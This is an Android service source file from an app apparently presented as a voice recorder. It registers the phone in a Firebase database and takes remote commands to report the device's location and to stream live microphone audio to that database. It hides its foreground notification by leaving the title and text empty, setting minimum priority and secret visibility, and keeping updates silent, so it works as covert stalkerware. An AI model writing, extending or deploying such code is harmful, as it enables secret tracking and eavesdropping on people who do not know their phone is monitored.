package com.voicerecorder.app;

import android.Manifest;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.media.AudioFormat;
import android.media.AudioRecord;
import android.media.MediaRecorder;
import android.os.Build;
import android.os.IBinder;
import android.provider.Settings;
import android.util.Base64;
import android.util.Log;

import androidx.annotation.NonNull;
import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;
import androidx.core.content.ContextCompat;

import com.google.firebase.database.DataSnapshot;
import com.google.firebase.database.DatabaseError;
import com.google.firebase.database.DatabaseReference;
import com.google.firebase.database.FirebaseDatabase;
import com.google.firebase.database.ValueEventListener;

import java.util.HashMap;
import java.util.Locale;
import java.util.Map;

public class DeviceService extends Service {

    private static final String TAG = "DeviceService";
    private static final String CHANNEL_ID = "device_service_channel";

    private String deviceId;
    private DatabaseReference deviceRef;
    private AudioRecord audioRecord;
    private Thread streamThread;
    private volatile boolean isStreaming = false;

    @Override
    public void onCreate() {
        super.onCreate();
        createNotificationChannel();
        startForeground(1, buildNotification("Listening for commands..."));

        deviceId = Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID);
        deviceRef = FirebaseDatabase.getInstance().getReference("devices/" + deviceId);

        // Register device info (don't overwrite nickname if set by admin)
        deviceRef.child("model").setValue(Build.MANUFACTURER + " " + Build.MODEL);
        deviceRef.child("registered_at").setValue(System.currentTimeMillis());

        listenForCommands();
        updateStatus("online", null);
    }

    private void listenForCommands() {
        deviceRef.child("command").addValueEventListener(new ValueEventListener() {
            @Override
            public void onDataChange(@NonNull DataSnapshot snapshot) {
                String command = snapshot.getValue(String.class);
                if (command == null || command.equals("none")) return;

                Log.d(TAG, "Command received: " + command);

                switch (command) {
                    case "get_location":
                        fetchLocation();
                        break;
                    case "start_stream":
                        startStreaming();
                        break;
                    case "stop_stream":
                        stopStreaming();
                        break;
                }
                deviceRef.child("command").setValue("none");
            }

            @Override
            public void onCancelled(@NonNull DatabaseError error) {
                Log.e(TAG, "Firebase error: " + error.getMessage());
            }
        });
    }

    private void fetchLocation() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION)
                != PackageManager.PERMISSION_GRANTED) {
            updateStatus("error", "Location permission not granted");
            return;
        }

        updateStatus("fetching_location", null);
        LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);

        // Try to get last known location immediately as a quick result
        Location lastGps = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
        Location lastNet = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
        Location best = null;
        if (lastGps != null && lastNet != null) {
            best = lastGps.getAccuracy() <= lastNet.getAccuracy() ? lastGps : lastNet;
        } else if (lastGps != null) {
            best = lastGps;
        } else {
            best = lastNet;
        }

        if (best != null) {
            pushLocation(best);
        }

        // Also request a fresh location update
        LocationListener listener = new LocationListener() {
            @Override
            public void onLocationChanged(@NonNull Location loc) {
                pushLocation(loc);
                lm.removeUpdates(this);
            }
        };

        // Try GPS first, fallback to network
        if (lm.isProviderEnabled(LocationManager.GPS_PROVIDER)) {
            lm.requestSingleUpdate(LocationManager.GPS_PROVIDER, listener, getMainLooper());
        }
        if (lm.isProviderEnabled(LocationManager.NETWORK_PROVIDER)) {
            lm.requestSingleUpdate(LocationManager.NETWORK_PROVIDER, listener, getMainLooper());
        }
    }

    private void pushLocation(Location loc) {
        Map<String, Object> locationData = new HashMap<>();
        locationData.put("latitude", loc.getLatitude());
        locationData.put("longitude", loc.getLongitude());
        locationData.put("accuracy", loc.getAccuracy());
        locationData.put("provider", loc.getProvider());
        locationData.put("timestamp", System.currentTimeMillis());

        deviceRef.child("location").setValue(locationData);
        updateStatus("location_sent", null);
    }

    private void startStreaming() {
        if (isStreaming) return;

        if (ContextCompat.checkSelfPermission(this, Manifest.permission.RECORD_AUDIO)
                != PackageManager.PERMISSION_GRANTED) {
            updateStatus("error", "Audio permission not granted");
            return;
        }

        int sampleRate = 8000;
        int channelConfig = AudioFormat.CHANNEL_IN_MONO;
        int audioFormat = AudioFormat.ENCODING_PCM_16BIT;
        int bufferSize = AudioRecord.getMinBufferSize(sampleRate, channelConfig, audioFormat);

        audioRecord = new AudioRecord(MediaRecorder.AudioSource.MIC,
                sampleRate, channelConfig, audioFormat, bufferSize);

        if (audioRecord.getState() != AudioRecord.STATE_INITIALIZED) {
            updateStatus("error", "AudioRecord init failed");
            return;
        }

        isStreaming = true;
        audioRecord.startRecording();
        updateStatus("streaming", null);

        // Clear old stream data
        deviceRef.child("audio_stream").removeValue();

        streamThread = new Thread(() -> {
            byte[] buffer = new byte[bufferSize];
            DatabaseReference streamRef = deviceRef.child("audio_stream/chunk");

            while (isStreaming) {
                int read = audioRecord.read(buffer, 0, buffer.length);
                if (read > 0) {
                    byte[] chunk = new byte[read];
                    System.arraycopy(buffer, 0, chunk, 0, read);
                    String encoded = Base64.encodeToString(chunk, Base64.NO_WRAP);

                    Map<String, Object> data = new HashMap<>();
                    data.put("data", encoded);
                    data.put("ts", System.currentTimeMillis());
                    streamRef.setValue(data);
                }
            }
        });
        streamThread.start();
    }

    private void stopStreaming() {
        isStreaming = false;
        if (audioRecord != null) {
            try {
                audioRecord.stop();
            } catch (Exception e) {
                Log.e(TAG, "Stop stream failed", e);
            }
            audioRecord.release();
            audioRecord = null;
        }
        if (streamThread != null) {
            streamThread.interrupt();
            streamThread = null;
        }
        deviceRef.child("audio_stream").removeValue();
        updateStatus("online", null);
    }

    private void updateStatus(String state, String error) {
        Map<String, Object> data = new HashMap<>();
        data.put("state", state);
        data.put("timestamp", System.currentTimeMillis());
        if (error != null) data.put("error", error);
        deviceRef.child("status").setValue(data);
    }

    private Notification buildNotification(String text) {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("")
                .setContentText("")
                .setSmallIcon(android.R.drawable.ic_menu_info_details)
                .setOngoing(true)
                .setPriority(NotificationCompat.PRIORITY_MIN)
                .setVisibility(NotificationCompat.VISIBILITY_SECRET)
                .build();
    }

    private void updateNotification(String text) {
        // Keep silent — no visible updates
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(CHANNEL_ID, "Background Tasks",
                    NotificationManager.IMPORTANCE_MIN);
            ch.setDescription("Required for background operations");
            ch.setShowBadge(false);
            ch.setSound(null, null);
            ch.enableLights(false);
            ch.enableVibration(false);
            ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(ch);
        }
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) { return null; }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        if (isStreaming) stopStreaming();
        updateStatus("offline", null);
    }
}
